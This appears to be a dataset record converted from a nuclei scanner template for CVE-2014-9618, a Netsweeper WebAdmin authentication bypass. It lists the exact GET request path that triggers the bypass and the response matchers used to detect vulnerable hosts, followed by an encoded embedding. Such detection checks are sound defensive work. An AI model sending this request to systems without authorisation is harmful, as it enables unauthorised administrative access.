# Slot: aa6385e5de4deca5
## Domain
security/nuclei/critical

## Invariant
Netsweeper - Authentication Bypass

## Context
tags: cve2014, cve, netsweeper, auth-bypass, packetstorm, edb, xss, vuln
cwe: CWE-287
provenance: nuclei-templates/http/cves/2014/CVE-2014-9618.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/webadmin/clientlogin/?srid=&action=showdeny&url=']

## Gate
- word part=body values=['name=formtag action="../clientlogin/?srid=&action=showdeny&url="', 'placeholder="Profile Manager">', '<title>Netsweeper WebAdmin</title>'] cond=and
- status part=body values=[200] cond=or

## Embedding
4OLxAQzxChbwDhz5CPYN/vIHAggMDgjt9Q4J3gLJE/v8/gz77fkGFAL/6vYW9ggMC/cY+QQTBvMUBgX4DAfPFQMM/O/pBwwJ3xX9MQ36CfH7BgcTBvr0ERn79PomAeX3EvLxf/v9+gMc7e7lDA4T9yDyFvgJEvYV+wkSCQQBBhsIFvkGBg8LAP8EAfENBwry+xbtI/fkCRrgAPsXBw/6AgvxCCgB0wIX6e3s+ffi+v34//kR7evqG/EK+gYN+Ob88fkH+PTqCdcnCRET4P//4gP3+P36C/D2/h0Q/eoM5Yj7BQsE6vTg9P8cDfHaAAwJ7AUN8/r0/w4AMwkb+fgbEt0KBP0JDf/qCwXdBP0BChD99AMRDRTz9Qf4BxD96OUEAP76GfH7KQn//gft8vn8A/YP6xAO5Q0SBfr+AfIICKP9BgX89w7l2+sNB/gE/iAS+fcDA/46CQAJ9hcC+unxGAQJ//z2E/PZC/X8/+QB/Q4GDP/6/TAX/eLsDQMDEAv8

## Metadata
- source: marked
- severity: critical
